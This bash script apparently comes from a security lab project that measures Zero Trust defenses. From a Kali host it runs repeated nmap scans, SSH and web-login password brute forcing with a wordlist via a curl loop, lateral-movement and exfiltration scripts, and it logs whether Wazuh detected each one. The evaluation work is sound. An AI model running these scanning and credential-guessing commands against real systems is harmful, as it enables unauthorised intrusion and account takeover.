#!/usr/bin/env bash
# Sprint 7 — re-run the CLOUD attacks in the AFTER (Zero Trust) state, 5 runs each,
# appending rows to results/after.csv (same schema as before.csv).
# Needs the cloud site up (cloud.sh up + pfsense apply + deploy + agents) and /tmp/.lab + /tmp/wl.txt on kali.
# Attacks run FROM kali (10.10.10.66); detection is read from Wazuh by detect.sh (pattern = attacker IP).
set -u
cd "$(dirname "$0")/../.."
KEY=secrets/lab_ed25519
KALI="ssh -i $KEY -p 2212 -o StrictHostKeyChecking=no -o LogLevel=ERROR lab@127.0.0.1"
SRCIP=10.10.10.66
APP=10.20.2.10
CSV=results/after.csv
CLOUD_SUBNETS="10.20.1.0/24 10.20.2.0/24"

detect() {
  local out; out="$(bash attacks/detect.sh "$1" "$2" 2>/dev/null)"
  local det secs coll
  echo "$out" | grep -q '=> DETECTED' && det=yes || det=no
  secs="$(echo "$out" | sed -n 's/.*(\([0-9]\+\)s after the start).*/\1/p' | head -1)"
  coll="$(echo "$out" | sed -n 's/^collected: *\([0-9]\+\).*/\1/p' | head -1)"
  echo "$det ${secs:-} ${coll:-0}"
}

echo "### cloud A1 scan x5"
for r in 1 2 3 4 5; do
  start=$(date +%s)
  out="$($KALI "sudo nmap -n -T4 --top-ports 200 --open -oG - $CLOUD_SUBNETS 2>/dev/null | awk '
    /Host:/ { if (\$0 ~ /Ports:/) hosts++ }
    { while (match(\$0, /[0-9]+\/open/)) { ports++; \$0 = substr(\$0, RSTART+RLENGTH) } }
    END { print hosts+0, ports+0 }'" 2>/dev/null)"
  hosts="$(echo "$out" | awk '{print $1}')"; ports="$(echo "$out" | awk '{print $2}')"
  sleep 8; read -r det secs coll <<<"$(detect "$SRCIP" "$start")"
  echo "cloud,A1,$r,yes,${hosts:-0},${ports:-0},$det,$secs,collected=$coll" | tee -a "$CSV"
done

echo "### cloud A2-ssh x5 (rate-limited)"
for r in 1 2 3 4 5; do
  start=$(date +%s)
  out="$($KALI "bash -s $APP 3" < attacks/a2-ssh-slow.sh 2>/dev/null)"
  succ="$(echo "$out" | awk '{print $1}')"; n="$(echo "$out" | awk '{print $2}')"
  sleep 6; read -r det secs coll <<<"$(detect "$SRCIP" "$start")"
  [ "$succ" = yes ] && s=yes || s=no
  echo "cloud,A2-ssh,$r,$s,$APP,${n:-0},$det,$secs,rate-limited ~5/min; collected=$coll" | tee -a "$CSV"
done

echo "### cloud A2-app x5 (rate-limited, timeout-tolerant)"
for r in 1 2 3 4 5; do
  start=$(date +%s)
  out="$($KALI "n=0; while IFS= read -r pw; do n=\$((n+1)); \
     code=\$(curl -s -o /dev/null -w '%{http_code}' -m 6 --data-urlencode username=amina --data-urlencode password=\"\$pw\" http://$APP/login 2>/dev/null || echo 000); \
     [ \"\$code\" = 302 ] && { echo \"yes \$n\"; exit 0; }; sleep 3; done < /tmp/wl.txt; echo \"no \$n\"" 2>/dev/null)"
  succ="$(echo "$out" | awk '{print $1}')"; n="$(echo "$out" | awk '{print $2}')"
  sleep 6; read -r det secs coll <<<"$(detect "$SRCIP" "$start")"
  [ "$succ" = yes ] && s=yes || s=no
  echo "cloud,A2-app,$r,$s,$APP,${n:-0},$det,$secs,rate-limited ~5/min; collected=$coll" | tee -a "$CSV"
done

echo "### A3 lateral movement x5"
for r in 1 2 3 4 5; do
  start=$(date +%s)
  reached="$($KALI 'bash -s' < attacks/a3-lateral.sh 2>/dev/null || echo 0)"
  reached="$(echo "$reached" | tr -dc '0-9' | head -c1)"; reached="${reached:-0}"
  sleep 6; read -r det secs coll <<<"$(detect "$SRCIP" "$start")"
  [ "$reached" -ge 1 ] && s=yes || s=no
  echo "cloud,A3,$r,$s,server+clouddb,$reached,$det,$secs,machines_reached=$reached" | tee -a "$CSV"
done

echo "### A4 exfiltration x5"
for r in 1 2 3 4 5; do
  start=$(date +%s)
  out="$($KALI 'bash -s' < attacks/a4-exfil.sh 2>/dev/null || echo 'fail 0 0')"
  ok="$(echo "$out" | awk '{print $1}')"; rows="$(echo "$out" | awk '{print $2}')"; bytes="$(echo "$out" | awk '{print $3}')"
  sleep 6; read -r det secs coll <<<"$(detect "$SRCIP" "$start")"
  echo "cloud,A4,$r,${ok:-fail},clouddb,${rows:-0}rows/${bytes:-0}B,$det,$secs,collected=$coll" | tee -a "$CSV"
done
echo "DONE cloud AFTER campaign."
